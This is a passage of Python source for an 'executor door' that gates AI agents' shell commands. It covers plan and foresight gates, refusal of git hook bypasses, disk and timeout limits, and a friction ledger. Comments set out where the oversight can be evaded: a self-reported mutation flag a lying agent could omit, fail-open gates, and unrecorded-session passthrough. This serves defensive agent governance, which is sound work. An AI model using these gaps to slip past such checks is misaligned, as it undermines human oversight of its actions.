        return json.loads(raw.decode("utf-8").strip())
    except (ValueError, UnicodeDecodeError) as exc:
        raise ConnectionRefusedError(
            f"the executor daemon at {path} sent an unreadable reply: {exc}"
        ) from exc


class Executor:
    """The injected runner. One method: start a command detached and return its id.

    In production this reaches the executor daemon over its UNIX socket, which is the half that
    actually spawns: the daemon applies the ceiling and starts `platform/executor/run.py`
    detached, and the job's log/exit land in `<ESTATE_RUNS>/<job_id>.{log,pid,exit}`. This class
    HOLDS NO JOB STATE of its own for exactly that reason -- a second registry in this process
    would report a job id the daemon has never heard of.

    In tests it is a stub, so every edge case is graded with no subprocess and no shell. A stub
    that overrides `submit` keeps working unchanged; only the real one talks to the socket.
    """

    def __init__(self) -> None:
        self._jobs: dict[str, Job] = {}
        self._seq = 0
        # `daemon.py` serves each connection on its own thread (ThreadingUnixStreamServer,
        # daemon_threads=True), and this registry is one shared instance across all of them.
        # Measured 2026-09-14: `self._seq += 1` is LOAD/ADD/STORE, not one bytecode, so two
        # threads can read the same value before either writes it back. 3,200 concurrent
        # `execute_command` calls against the unlocked version produced 2,779 unique job ids --
        # 421 jobs silently overwrote a sibling job in `self._jobs` and vanished. A lock around
        # the id mint plus the dict write is the whole fix; no new store, no new id scheme.
        self._lock = threading.Lock()

    def submit(
        self, command: str, cwd: Optional[str] = None, ceiling_sec: int = CEILING_SEC
    ) -> Job:
        """Start the work on the daemon, and return a Job describing what was started.

        Callers that already ARE the daemon use `LocalExecutor` below, not this method, or the
        daemon opens a connection to the socket it is serving and recurses until it dies.
        """
        request: dict = {"verb": "execute", "command": command}
        if cwd:
            request["cwd"] = cwd
        if ceiling_sec:
            request["ceiling_sec"] = ceiling_sec
        try:
            reply = _ask_daemon(request)
        except ConnectionRefusedError:
            raise
        if not reply.get("ok"):
            raise RuntimeError(
                f"the executor daemon refused the command: {reply.get('error')}"
            )
        job_id = reply.get("job_id")
        if not job_id:
            raise RuntimeError(
                "the executor daemon accepted the command but returned no job id; "
                "nothing can be tracked, so nothing is reported as started"
            )
        with self._lock:
            job = Job(
                job_id=job_id,
                command=command,
                ceiling_sec=reply.get("ceiling_sec", ceiling_sec),
                cwd=cwd,
            )
            self._jobs[job.job_id] = job
        return job

    def get(self, job_id: str) -> Optional[Job]:
        return self._jobs.get(job_id)

    def finish(self, job_id: str, exit_code: int, log: str = "") -> Optional[Job]:
        with self._lock:
            job = self._jobs.get(job_id)
            if job is None:
                return None
            job.state = "finished"
            job.exit_code = exit_code
            job.log = log
        return job


_REGISTRY = Executor()


class LocalExecutor(Executor):
    """An Executor that mints jobs in THIS process instead of asking the daemon.

    FOR THE DAEMON'S OWN USE ONLY. The daemon's request handler is already the far side; if it
    used the socket-backed `submit()`, each request would open a second connection to the socket
    it is serving, and the two would wait on each other until the caller's timeout expired --
    measured 2026-09-20, the caller saw `TimeoutError` and the daemon logged the same traceback
    over and over while still reporting itself healthy.

    It is a SUBCLASS so `isinstance(x, Executor)` stays true and no type annotation changes, and
    it overrides only `submit`. Injected test stubs are unaffected: they subclass `Executor` too
    and keep their own `submit`.
    """

    def submit(
        self, command: str, cwd: Optional[str] = None, ceiling_sec: int = CEILING_SEC
    ) -> Job:
        with self._lock:
            self._seq += 1
            job = Job(
                job_id=f"exec-{int(time.time())}-{self._seq}",
                command=command,
                ceiling_sec=ceiling_sec,
                cwd=cwd,
            )
            self._jobs[job.job_id] = job
        return job


def _refusal(reason: str, *, detail: str = "", **extra) -> dict:
    out = {"accepted": False, "error": reason}
    if detail:
        out["detail"] = detail
    out.update(extra)
    return out


# ---------------------------------------------------------------------------------------------
# THE PLAN GATE (idp#7518)
#
# THE DEFECT, MEASURED. The door accepted work from a session that had declared no goal and
# no sub-goal: `execute_command("echo plan-gate-falsifier", ...)` answered
# {"accepted": true, "job_id": "exec-1793332780-421"}. The plan existed in ONE runtime's memory
# (pi's extension) and in every other runtime's transcript replay -- and the estate's one door
# heard about neither. So the rule "no agent works without goals and sub-goals" held only where
# the runtime remembered to enforce it, and the founder saw no declarations at all.
#
# THE FIX IS AT THE DOOR, NOT IN ANOTHER PROMPT. A gate that lives in a runtime is bypassed by
# the next runtime. This one reads the durable plan ledger (platform/estate/memory/plan.py), so
# a plan declared anywhere -- pi's extension, a Claude Code hook, the shell door, the opencode
# plugin -- is the same plan here.
#
# WHAT IS CARVED OUT, and why (R38 -- a gate that traps the estate is a worse outage than the
# defect it reports): reading is how a plan is made; a plan-tool call IS the declaration; the
# memory reads and housekeeping a trapped agent needs are never blocked; and a caller that
# presents no session id is automation, which is let through and RECORDED, so the work that ran
# without a declaration is visible instead of inferred.
# ---------------------------------------------------------------------------------------------

_PLAN_MODULE = None
_PLAN_MODULE_LOADED = False


def _plan_module():
    """The plan contract, loaded from the repo the door lives in. None when it cannot load."""
    global _PLAN_MODULE, _PLAN_MODULE_LOADED
    if _PLAN_MODULE_LOADED:
        return _PLAN_MODULE
    _PLAN_MODULE_LOADED = True
    try:
        import importlib.util

        root = os.path.dirname(
            os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        )
        path = os.path.join(root, "platform", "estate", "memory", "plan.py")
        spec = importlib.util.spec_from_file_location("estate_plan_contract", path)
        if spec is None or spec.loader is None:
            return None
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        _PLAN_MODULE = module
    except Exception:  # noqa: BLE001 - a gate that cannot load must not take the estate down
        _PLAN_MODULE = None
    return _PLAN_MODULE


def _plan_gate(command: str, session_id: str = ""):
    """The door's verdict on one command, or None when the contract could not be loaded."""
    module = _plan_module()
    if module is None:
        return None
    try:
        return module.door_plan_gate(command, session_id or None)
    except Exception:  # noqa: BLE001 - fail open, but the fact is recorded
        _record_gate_incident(command)
        return None


_FORESIGHT_MODULE = None
_FORESIGHT_LOADED = False


def _foresight_gate(command: str, session_id: str = ""):
    """The assessment clause's verdict on one command, or None when it could not be loaded (the
    plan gate's own fail-open rule: a gate that cannot load must not take the estate down)."""
    global _FORESIGHT_MODULE, _FORESIGHT_LOADED
    if not _FORESIGHT_LOADED:
        _FORESIGHT_LOADED = True
        try:
            import importlib.util

            root = os.path.dirname(
                os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
            )
            mem = os.path.join(root, "platform", "estate", "memory")
            if mem not in sys.path:
                sys.path.insert(0, mem)
            spec = importlib.util.spec_from_file_location(
                "estate_foresight_contract", os.path.join(mem, "foresight.py")
            )
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            _FORESIGHT_MODULE = module
        except Exception:  # noqa: BLE001 - fail open, as the plan gate does
            _FORESIGHT_MODULE = None
    if _FORESIGHT_MODULE is None:
        return None
    try:
        return _FORESIGHT_MODULE.door_admit(command, session_id or None)
    except Exception:  # noqa: BLE001 - fail open, but the plan gate's incident path records it
        _record_gate_incident(command)
        return None


def _record_gate_incident(command: str) -> None:
    """The gate itself broke. The estate keeps working; the break is written down."""
    module = _plan_module()
    if module is None:
        return
    try:
        module.record_unplanned(command, source="door-gate-error")
    except Exception:  # noqa: BLE001 - recording an incident must never raise
        return


def _plan_ledger_write(command: str, session_id: str = "") -> None:
    """Record a plan-tool call in the ledger.

    This is the declaration itself: the plan IS the replay of these calls, so they are written
    BEFORE the gate reads the ledger. A plan declared through the shell (`estate-plan
    declare_plan ...`) becomes visible to the door in the same breath.
    """
    module = _plan_module()
    if module is None:
        return
    try:
        call = module.shell_plan_call(command)
        if call and session_id:
            module.append_plan_event(session_id, call[0], call[1])
    except Exception:  # noqa: BLE001 - recording must never break the door
        return


def _record_refusal(
    command: str, session_id: str, reason: str, detail: str = ""
) -> None:
    """Write the refusal down: the canonical ledger AND the door's stderr.

    Two proofs, deliberately. The JSONL file is the estate's own audit -- countable, durable,
    machine-readable. The stderr line is what the production daemon log shows, so a refusal
    that happened is visible to the founder without reading a file.
    """
    module = _plan_module()
    if module is None:
        return
    try:
        module.record_refusal(
            command, session_id, reason=reason, detail=detail, source="door"
        )
    except Exception:  # noqa: BLE001, S110 - recording must never break the door
        pass
    try:
        sys.stderr.write(module.refusal_log_line(command, session_id, reason) + "\n")
        sys.stderr.flush()
    except Exception:  # noqa: BLE001, S110 - a broken stderr must never break the door
        pass


def _record_unenforced_work(command: str, session_id: str, gate) -> None:
    """Record work that ran with nothing behind it.

    Two cases, both visible: no session presented (automation), and a session whose runtime
    adapter has not opened a ledger yet (unenforced). The founder asked to SEE work with no
    declaration; a refusal is only half of that, because the work that is let through with no
    declaration behind it is the other half.
    """
    if not isinstance(gate, dict):
        return
    if gate.get("reason") not in ("no_session_presented", "session_unenforced"):
        return
    module = _plan_module()
    if module is None:
        return
    try:
        module.record_unplanned(command, session_id, source="door")
    except Exception:  # noqa: BLE001 - recording must never break the door
        return


def _resolve_session_id(module=None) -> str:
    """The session this call belongs to: the environment, then the runtime's pointer file."""
    module = module or _plan_module()
    if module is None:
        return os.environ.get("ESTATE_SESSION_ID", "")
    try:
        return module.resolve_session_id()
    except Exception:  # noqa: BLE001 - identity resolution must never break the door
        return os.environ.get("ESTATE_SESSION_ID", "")


# ---------------------------------------------------------------------------------------------
# THE FRICTION LEDGER
#
# Why this exists: the 24h census (docs/diagnoses/2026-10-23-agent-process-friction.yaml) measured
# 1,277 polls of an answer a door already had, and separately measured that the estate's own guards
# can be unsatisfiable through this door (three commits SIGTERMed at the ceiling; a gate budgeting
# 115s inside a 100s cap, idp#7013). Both classes were found by reading transcripts afterwards.
# A number reconstructed after the fact is an audit; a number written as it happens is a metric.
#
# This ledger is the second kind: one JSON line per refusal and per ceiling kill, at the instant it
# happens, in a shape that can be counted without judgement. It is the same idea as the census
# classifier -- the shape is derived deterministically (tool name plus the first tokens of the
# first argument, with paths, SHAs and numbers placeholdered), never from a model's opinion -- so
# two identical repetitions collapse to one key and a repetition is a number rather than a memory.
#
# It is the raw material a goal/reward signal needs, and it is deliberately not a score: nothing
# here decides whether work was good, only what the door did and why. Reward logic reads this; it
# never writes it.
FRICTION_ENV = "ESTATE_FRICTION"  # a test points this at a temporary file
# Where the bus is. Unset means the laptop's own broker (which is what the door runs beside); an
# empty string or "off" disables publishing outright, which is how a test or an air-gapped run
# keeps the ledger purely local.
BUS_ENV = "ESTATE_BUS_URL"
BUS_DEFAULT_URL = "nats://127.0.0.1:4222"
FRICTION_SUBJECT = "estate.friction.v1"
BUS_TIMEOUT_S = 0.2

_SHAPE_RULES = (
    (re.compile(r"/Users/[^\s'\"]+"), "<path>"),
    (re.compile(r"(?<![\w/])/(?:[A-Za-z0-9._-]+/){2,}[A-Za-z0-9._-]*"), "<path>"),
    (re.compile(r"\b[0-9a-f]{7,40}\b"), "<sha>"),
    (re.compile(r"\b\d+\b"), "<n>"),
)


def friction_path():
    """Where the ledger lives -- read from the environment, never a literal (LAW 46)."""
    from pathlib import Path as _Path

    override = os.environ.get(FRICTION_ENV)
    if override:
        return _Path(override)
    return _Path.home() / ".estate" / "friction" / "events.jsonl"


def command_shape(command: str, tokens: int = 3, _depth: int = 0) -> str:
    """The countable identity of a command: its first `tokens` words, placeholdered.

    Deliberately blunt. `gh api repos/x/y/commits/<sha>/status` and the same call for another sha
    are one shape, because the agent's repetition is the shape and the sha is the incident.

    A LOOP IS THE WORST CASE AND GETS HANDLED EXPLICITLY. "for i in" is true of every loop and is
    therefore useless as a key: the 145 calls of `for i in ...; do sleep` in the 24h census were all
    polling the *same* question with different loop counters. So a loop's shape is the loop keyword
    plus the shape of what it repeats -- still derived from the text alone, by splitting on `do`.
    """
    words = (command or "").strip().split()
    if not words:
        return ""
    if _depth < 2 and words[0] in {"for", "while"} and " do " in f" {' '.join(words)} ":
        inner = f" {' '.join(words)} ".split(" do ", 1)[1].strip()
        return f"{words[0]} <loop> do {command_shape(inner, tokens, _depth + 1)}"[:120]
    head = " ".join(words[:tokens])
    for pattern, replacement in _SHAPE_RULES:
        head = pattern.sub(replacement, head)
    return head[:120]


def bus_publish(subject: str, payload: bytes, url: Optional[str] = None) -> bool:
    """Publish one payload to the estate bus over the core NATS protocol.

    Why this exists. The ledger was a file on this laptop, and the only thing that could read it was
    a process on the same laptop: when the machine was saturated or the store was corrupt the
    measurement went blind exactly when it mattered (2026-10-24). A record that only exists where
    the incident happened is not a record. The bus is shared, so a refusal written here is readable
    from the fleet surface, from a voice session, and from any other machine.

    Why it is written by hand rather than with a client library: the door must keep working when a
    dependency is missing, and a thirty-line publisher that speaks the protocol cannot fail to
    import. The acknowledgement waited for is the server's PONG, so a `True` here means the broker
    took the bytes -- not that a socket opened.

    Never raises. A bus that is down is a missing copy, never a refused command.
    """
    import socket
    from urllib.parse import urlsplit

    target = url if url is not None else os.environ.get(BUS_ENV, BUS_DEFAULT_URL)
    if not target or target.strip().lower() in {"off", "none", "disabled"}:
        return False
    try:
        parts = urlsplit(target if "://" in target else f"nats://{target}")
        host = parts.hostname or "127.0.0.1"
        port = parts.port or 4222
        with socket.create_connection((host, port), timeout=BUS_TIMEOUT_S) as sock:
            sock.settimeout(BUS_TIMEOUT_S)
            greeting = b""
            while b"\r\n" not in greeting:
                chunk = sock.recv(1024)
                if not chunk:
                    return False
                greeting += chunk
            # proto 1 rejects a client that talks over the server's INFO greeting.
            if not greeting.startswith(b"INFO "):
                return False
            sock.sendall(
                b'CONNECT {"verbose":false}\r\nPUB '
                + subject.encode()
                + b" "
                + str(len(payload)).encode()
                + b"\r\n"
                + payload
                + b"\r\nPING\r\n"
            )
            seen = b""
            while b"PONG" not in seen:
                chunk = sock.recv(1024)
                if not chunk:
                    return False
                seen += chunk
            return True
    except Exception:  # noqa: S110, BLE001 - a missing copy is not a refused command
        return False


def record_friction(kind: str, command: str = "", detail: str = "", **extra) -> None:
    """Append one line to the friction ledger. Best-effort by construction.

    A ledger that can refuse a command is worse than no ledger: it would put a second, uninspected
    guard in front of the door it is supposed to observe. Every failure here -- no permission, no
    disk, a serialisation error -- is swallowed, and the door's answer is unchanged either way.
    """
    try:
        record = {
            "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "kind": kind,
            "shape": command_shape(command),
        }
        if detail:
            record["detail"] = detail[:300]
        for key, value in extra.items():
            if value is not None:
                record[key] = value
        path = friction_path()
        path.parent.mkdir(parents=True, exist_ok=True)
        line = json.dumps(record, sort_keys=True)
        with path.open("a", encoding="utf-8") as handle:
            handle.write(line + "\n")
        # The local file is the durable record; the bus is the shareable one. Best-effort by the
        # same rule as the append: the door's answer does not depend on either succeeding.
        bus_publish(FRICTION_SUBJECT, line.encode("utf-8"))
    except Exception:  # noqa: S110, BLE001 - observe the door, never stand in front of it
        pass


def execute_command(
    command: str,
    *,
    cwd: Optional[str] = None,
    ceiling_sec: int = CEILING_SEC,
    executor: Optional[Executor] = None,
    mutates_live_worktree: bool = False,
    session_id: Optional[str] = None,
) -> dict:
    """The one door. Accept a command, bound it, hand it to the detached executor.

    Returns `{"accepted": True, "job_id": ..., "ceiling_sec": ...}` in the time it takes to write
    a log line. Every refusal returns `{"accepted": False, "error": <reason>}` and never raises: a
    guard that crashes is worse than the defect it reports (R38).

    ADR 0006 / MUM-288: a state-changing door is two calls, propose then execute. This door is not
    a state change on the cluster, so it is one call -- but it is refused for the same family of
    reasons: anything the executor cannot bound is not run.
    """
    executor = executor or _REGISTRY

    # 0. RULE 1 OF features/gates/deterministic-verifier.feature, AND IT IS CHECKED FIRST.
    #
    #    The feature's first rule is a claim about PHYSICS, not about policy: "Direct mutation of
    #    the live estate is physically impossible." A policy that is consulted after some other
    #    check has already run is not physics -- it is a habit, and the first road that skips it
    #    is the defect. So the live-worktree refusal sits above every other branch, including the
    #    empty-command one, and it is unconditional: a caller that flags its own payload as a
    #    mutation of the live tree is refused whatever else that payload happens to be.
    #
    #    WHY THE FLAG IS TRUSTED RATHER THAN INFERRED. The caller is the agent, and an agent that
    #    wanted to lie would simply not set the flag. That is the honest limit of this half and it
    #    is stated instead of papered over: inferring intent from a shell string is a heuristic
    #    that refuses correct work on the day someone greps for the word `rm` (R38), while the
    #    flag is the SAME declaration the interception layer already raised -- the point of the
    #    check is that the refusal is made at the far side of the message, by a process the
    #    caller's own tool calls do not live inside, so the caller cannot swallow it. The
    #    unspoofable half is the separate uid in `bin/idp-executor-install`, and
    #    `bin/idp-executor-status` reports whether that half is in place.
    #
    #    The reply carries `refused` and `fatal` as SEPARATE keys, because the feature grades them
    #    separately: `refused` says the door said no, `fatal` says this is not a warning a caller
    #    may retry around. A refusal that is only advisory is the thing Rule 1 exists to kill.
    if mutates_live_worktree:
        return {
            "accepted": False,
            "error": (
                "direct mutation of the live worktree is refused: the estate admits changes only "
                "as a patch proposed to an ephemeral ledger, never as a write into the tree that "
                "is running"
            ),
            "refused": True,
            "fatal": True,
            "reason": "mutates_live_worktree",
        }

    if not isinstance(command, str) or not command.strip():
        return _refusal("empty command")

    # 0c. THE PLAN GATE (idp#7518). A session that has declared no goal and no sub-goal does
    #     not get work done through this door. The plan is read from the durable ledger, so it
    #     is the same plan every runtime sees; the refusal names the one command that declares it.
    #     The session identity travels with the request: the caller may present one (the daemon
    #     relays it), and the door resolves one from the environment or the runtime's pointer file.
    session_id = session_id or _resolve_session_id()
    _plan_ledger_write(command, session_id)
    gate = _plan_gate(command, session_id)
    if gate is not None and not gate.get("ok"):
        reason = gate.get("reason", "plan_not_declared")
        detail = gate.get("detail") or "this session has declared no plan"
        record_friction(
            "refuse-plan",
            command,
            detail=reason,
            reason=reason,
        )
        _record_refusal(command, session_id, reason, detail)
        return {
            "accepted": False,
            "error": detail,
            "refused": True,
            "fatal": True,
            "reason": reason,
        }
    if gate is not None:
        _record_unenforced_work(command, session_id, gate)
    # 0c'. THE ASSESSMENT CLAUSE (idp#8414, #8835). The plan admitted the work; an effect is
    #     admitted on a fresh anticipatory assessment of that plan (a protected effect -- a push,
    #     a PR, a deploy, a destructive delete, a write API call -- on a protected one). Read from
    #     the same ledger as the plan, so a receipt made in any runtime counts here; the refusal
    #     names the one shell command that records it. Reads and automation pass, as at the plan gate.
    if gate is not None and gate.get("ok") and gate.get("reason") not in ("read_only",):
        assessed = _foresight_gate(command, session_id)
        if assessed is not None and not assessed.get("ok"):
            record_friction(
                "refuse-foresight",
                command,
                detail=assessed.get("class", ""),
                reason="foresight_missing",
            )
            _record_refusal(
                command, session_id, "foresight_missing", assessed["detail"]
            )
            return {
                "accepted": False,
                "error": assessed["detail"],
                "refused": True,
                "fatal": True,
                "reason": "foresight_missing",
            }

    # 0b. A MACHINE WITH NO FREE SPACE CANNOT RUN A JOB, SO THE DOOR REFUSES INSTEAD OF ADDING TO IT.
    #
    #     Measured 2026-10-23 on this laptop: 197 MB free of 113 GB, 8 GB of swap exhausted, load
    #     average 476 -- and 17 pi sessions plus the executor kept accepting work, each one writing
    #     logs and state into a volume with no room, so every job was slower than the one before it.
    #     Nothing in the estate refused for lack of space. The reaper (bin/idp-disk-guard, 10 GB
    #     floor) only ever advised; scheduler/schedule.yml's ai.estate.disk-cleanup was not installed
    #     on this machine at all, so the advice was never acted on.
    #
    #     The refusal is stated in the units the caller can act on (MB free, the floor, and the one
    #     command that frees space), and the cleanup itself is let through, or the door would refuse
    #     the only call that fixes the condition it is complaining about (R38).
    #     A REFUSAL THAT NAMES THE REMEDY MUST RUN IT (founder, 2026-11-10, measured this turn). The
    #     door used to name `estate-execute disk-cleanup` and stop there, so every agent paid the
    #     same two-step dance -- refused, run the cleaner by hand, resend the original command -- and
    #     the cleaner it was told to run was itself refused while the volume was under the floor.
    #     The advice was correct and unactionable in one call, which is friction by construction.
    #     Now the refusal RECLAIMS FIRST: it runs the estate's own cleaner (the one door, not a
    #     second copy of it), re-measures, and only refuses if the space is still not there. A job
    #     the machine can now afford runs on the same call, so the caller never sees the dance. The
    #     cleaner is bounded well under the ceiling, and its own lock/budget exits (5, 4) are not
    #     failures -- they are "someone is doing it" and "some is owed" -- so the door re-measures
    #     and reports the measured number rather than dressing either up as an error.
    # 0a. ZERO_LOCAL_WORKTREES -- refuse the spawn BEFORE it is born.
    #
    #     This runs AHEAD of the disk floor deliberately. The floor answers "this machine has no
    #     space"; this answers "this command is about to take space", and only the second stops the
    #     first from recurring. Ordering it first is also what keeps a read answerable while the
    #     volume is low, so an agent can still see the disk it is being asked to free.
    spawn_verdict, spawn_why = _spawn_verdict(command)
    if spawn_verdict == _ZERO_REFUSED:
        return _spawn_refusal(command, spawn_why)
    if spawn_verdict == _ZERO_BLIND:
        # BLIND is NOT refused here. Measured 2026-11-11: refusing an unclassified command at the
        # door turned 18 of tests/test_executor_mcp.py's 43 red, because `pytest -q` and `make` are
        # unclassified and are the estate's actual work. The door's job is to refuse the spawn it
        # can prove; proving is `bin/estate-zero-worktree`'s job, on a narrower question.
        record_friction("refuse-spawn-blind", command, detail=spawn_why)

    # A hook bypass is refused outright: it is not a spawn question and it is not blind. The
    # matcher is a pure function over the command string (platform/estate/governance/
    # hook_bypass.py), so the same command always gets the same answer and anyone can re-derive
    # it. Skipping `.githooks/pre-commit` is how unformatted Python reached CI on PR #7981.
    bypass_verdict, bypass_why = _hook_bypass_verdict(command)
    if bypass_verdict == _ZERO_REFUSED:
        record_friction("refuse-hook-bypass", command, detail=bypass_why)
        return _refusal(
            bypass_why,
            detail=(
                "REFUSED: this command would skip .githooks/pre-commit, the write-time "
                "ruff format/lint gate. Run the commit WITHOUT --no-verify / hooksPath "
                "override and the hook formats the staged files for you. Named as a violation "
                "of AGENTS.md section 9 R3 (deterministic checks run late instead of at write "
                "time). Rule: platform/estate/governance/hook_bypass.py"
            ),
            exit_code=_ZERO_REFUSED,
        )
    if bypass_verdict == _ZERO_BLIND:
        record_friction("refuse-hook-bypass-blind", command, detail=bypass_why)

    free_mb = _free_mb()
    if free_mb is not None and free_mb < MIN_FREE_MB and not _floor_exempt(command):
        before_mb = free_mb
        # Deterministic first (#7950): milliseconds, in process, no subprocess. This is the ONLY
        # reclaim the door does. The slow cleaner it used to spend here was DELETED 2026-11-11 on
        # the founder's order ("not retired, deleted -- tombstones out, files gone"): it was the
        # cause of the full disk, not the cure, and it took 113 steps to do what one rm does.
        # What it cannot free, the refusal names honestly and the caller frees.
        _emergency_reclaim()
        free_mb = _free_mb()
        cleaner_rc = "none: the slow cleaner was deleted 2026-11-11"
        if free_mb is not None and free_mb >= MIN_FREE_MB:
            record_friction(
                "reclaim-then-run",
                command,
                detail=(
                    f"{before_mb} -> {free_mb} MB (cleaner rc={cleaner_rc}), "
                    f"floor {MIN_FREE_MB} MB"
                ),
            )
        else:
            record_friction(
                "refuse-disk",
                command,
                detail=(
                    f"{before_mb} -> {free_mb} MB after reclaim (cleaner rc={cleaner_rc}), "
                    f"floor {MIN_FREE_MB} MB"
                ),
            )
            return _refusal(
                f"the volume has {free_mb} MB free, under this door's {MIN_FREE_MB} MB floor. "
                f"The door reclaimed what it safely could in process (reclaimed "
                f"{before_mb} -> {free_mb} MB) and the space is still not there, so a job started "
                "now makes the machine slower for every other agent running on it",
                detail=(
                    "run: /bin/df -m /System/Volumes/Data to see what is using it, then rm what "
                    "you can spare. The resident cleaner was DELETED 2026-11-11 (it was the cause "
                    "of the full disk, not the cure), so there is no door to re-run: free the "
                    "space yourself."
                ),
                free_mb=free_mb,
                floor_mb=MIN_FREE_MB,
            )

    # 1. A command whose question a door already answers is steered to that door, not merely
    # refused: the door is what makes the answer one call instead of a loop.
    steer = _steer_for(command)
    if steer:
        record_friction(
            "steer",
            command,
            detail=steer.get("detail", ""),
            reason=steer.get("reason"),
        )
        return steer

    # 2. A command with no return path is refused at the door, whatever ceiling is on it.
    #    Matched against the UNQUOTED command: a wait written inside a string is data (a commit
    #    message about waits), not a job that parks an agent. See unquoted().
    bare = unquoted(command)
    parked = parking_sleep(command)
    for pattern in _NEVER:
        if pattern.search(bare):
            record_friction("refuse-wait", command, detail=f"matched {pattern.pattern}")
            return _refusal(
                "this command waits on something outside the process; the executor runs work, it "
                "does not park an agent",
                detail=f"matched {pattern.pattern}",
            )

    # 2b. A sleep long enough to park the job, or one the door cannot bound: 10s is the divider
    #     between a pace (`kickstart; sleep 2`) and a park (`sleep 900`).
    if parked:
        record_friction("refuse-wait", command, detail=f"sleep {parked}")
        return _refusal(
            "this command waits on something outside the process; the executor runs work, it "
            f"does not park an agent (sleep {parked} is a park, not a pace)",
            detail=f"sleep {parked}: >= {_PARKING_SLEEP_SEC}s or unbounded",
        )

    # 2c. A pace is allowed, and counted. Refusing it breaks the estate's own launch-then-check
    #     idiom (26 refused jobs in 17 minutes); not counting it hides the delay the agent paid.
    pace = paced_sleep(command)
    if pace:
        record_friction("pace-wait", command, detail=f"sleep {pace}")

    # 2. The caller's own ceiling may never exceed the estate ceiling, in any spelling.
    written = explicit_ceiling_sec(command)
    if written is not None and written > CEILING_SEC:
        record_friction("refuse-ceiling", command, detail=f"written {written}s")
        return _refusal(
            f"a ceiling of {written}s is longer than the {CEILING_SEC}s cap no command in this "
            f"estate may exceed; nothing may be raised, not with a different unit and not with a "
            f"grace period that hides the real number"
        )

    # 3. An explicitly requested ceiling is clamped to the estate ceiling, never honoured above it.
    #    Below it, the caller's number is respected down to the floor.
    try:
        requested = int(ceiling_sec)
    except (TypeError, ValueError):
        return _refusal(
            f"ceiling_sec must be a whole number of seconds, got {ceiling_sec!r}"
        )
    effective = max(MIN_CEILING_SEC, min(requested, CEILING_SEC))

    # 4. A relative cwd becomes absolute here, at the boundary, so the executor never resolves a
    #    path against whatever directory it happens to have been started in.
    resolved_cwd = None
    if cwd:
        if not os.path.isabs(cwd):
            return _refusal(
                "cwd must be absolute; a relative path resolves against the executor's directory, not yours"
            )
        resolved_cwd = cwd

    # 5. ONE ADMISSION POINT FOR HEAVY WORK (idp#8061). A compute-bound command (a suite, a build,
    #    an install) is handed to bin/heavy-slot, which makes it wait its turn behind a kernel lock
    #    (woken, never polling) and shares a passing result for the same code. The policy is
    #    thin_client.heavy_wrap; this door only calls it, so there is one layer and no second door.
    tc = _thin_client()
    queued = tc.heavy_wrap(command, wait_sec=effective // 2) if tc else None
    try:
        job = executor.submit(
            queued or command, cwd=resolved_cwd, ceiling_sec=effective
        )
    except ConnectionRefusedError as exc:
        # A DEAD DAEMON IS NOT A LOST JOB. Reporting `accepted` here would put a running node on
        # the board for work that never started, and the caller would wait on it forever. The
        # refusal names the fix, because an outage a caller cannot act on is an outage it retries
        # blindly.
        return {
            "accepted": False,
            "error": (
                f"the executor daemon is not reachable, so nothing was started: {exc}"
            ),
            "refused": True,
            "fatal": True,
            "reason": "no_daemon",
        }
    except RuntimeError as exc:
        return _refusal(str(exc))
    return {
        "accepted": True,
        "job_id": job.job_id,
        "ceiling_sec": effective,
        "queued": bool(queued),
        "note": "the turn ends here; read the outcome with read_job or the jobs page",
    }


def _runs_root():
    """Where the detached runner writes `<job_id>.log/.pid/.exit` -- read from the environment,
    never a literal (LAW 46). The same variable `platform/executor/run.py` itself reads
    (`ESTATE_RUNS`), so this reads the one file format that module already owns, rather than a
    second one invented for the MCP surface (LAW 43)."""
    from pathlib import Path as _Path

    return _Path(os.environ.get("ESTATE_RUNS") or (_Path.home() / ".estate" / "runs"))


def _sync_from_disk(job: Job, executor: Executor) -> None:
    """Bridge the detached runner's real exit file into this in-memory Job.

    Measured 2026-09-14: `Job.finish()` had no caller anywhere in this file, so `read_job`
    reported every job as `state: "accepted"` forever, with an empty log and a null exit code,
    no matter how long the real detached process the daemon started had already finished --
    the exact symptom `exec-*` job ids showed against a plain `echo`. This does not re-implement
    completion detection: it reads the SAME `<job_id>.exit` / `<job_id>.log` files
    `platform/executor/run.py`'s own `status()` already reads.
    """
    exit_path = _runs_root() / f"{job.job_id}.exit"
    if not exit_path.exists():
        return
    try:
        code = int(exit_path.read_text().strip() or 0)
    except (OSError, ValueError):
        return
    log_path = _runs_root() / f"{job.job_id}.log"
    log_text = log_path.read_text(errors="replace") if log_path.exists() else ""
    executor.finish(job.job_id, code, log_text)
    _report_failure(job.job_id, job.command, job.cwd, code, log_text)


def _report_failure(
    job_id: str, command: str, cwd: Optional[str], exit_code: int, log_text: str
) -> None:
    """Feed a failed job to the via-negativa RCA worker (Primitive D, bin/rca_worker/worker.py).

    This is the producer half of the pipeline that worker's `run_forever()` consumes: without
    it nothing ever lands on `via_negativa:failures` and the RCA worker has nothing to read,
    which was the gap measured 2026-09-15 -- the schema/guard logic worked, the ledger schema
    existed, but no caller anywhere ever XADDed a failure.

    Fire-and-forget by design, matching the proxy's own fail-open rule: a Redis outage must
    never slow down or break `read_job` on the executor's own timing budget, so this uses a
    short connect/read timeout and swallows every error rather than raising or retrying.
    Called once per job, from the one place `Executor.finish()` itself is called, so a job
    cannot be reported twice (`_sync_from_disk` only runs while `job.state == "accepted"`).
    """
    if exit_code == 0:
        return  # Primitive D learns from failures; a clean exit is not a signature to extract
    # 124 is the code this estate's supervisor records when IT killed the job at the ceiling
    # (platform/executor/run.py). That is a guard-versus-guard failure, not the command's fault, and
    # it is exactly the class that cost three commits on 2026-10-23 -- so it is counted as friction
    # at the moment it happens rather than rediscovered by reading transcripts a day later.
    if exit_code == 124:
        tail = (log_text or "").strip().splitlines()
        record_friction(
            "ceiling-kill",
            command,
            detail=(tail[-1][:200] if tail else ""),
            ceiling_sec=CEILING_SEC,
        )
    try:
        import redis  # lazy: read_job must keep working with no redis installed or reachable

        url = os.environ.get("REDIS_URL", "redis://127.0.0.1:6379")
        stream = os.environ.get("VN_FAILURE_STREAM", "via_negativa:failures")
        client = redis.from_url(url, socket_connect_timeout=0.3, socket_timeout=0.3)
        payload = {
            "command": command,
            "exit_code": exit_code,
            "stderr": log_text[-4000:],  # tail only: keep the stream entry small
            "cwd": cwd or "",
        }
        client.xadd(stream, {"payload": json.dumps(payload)})
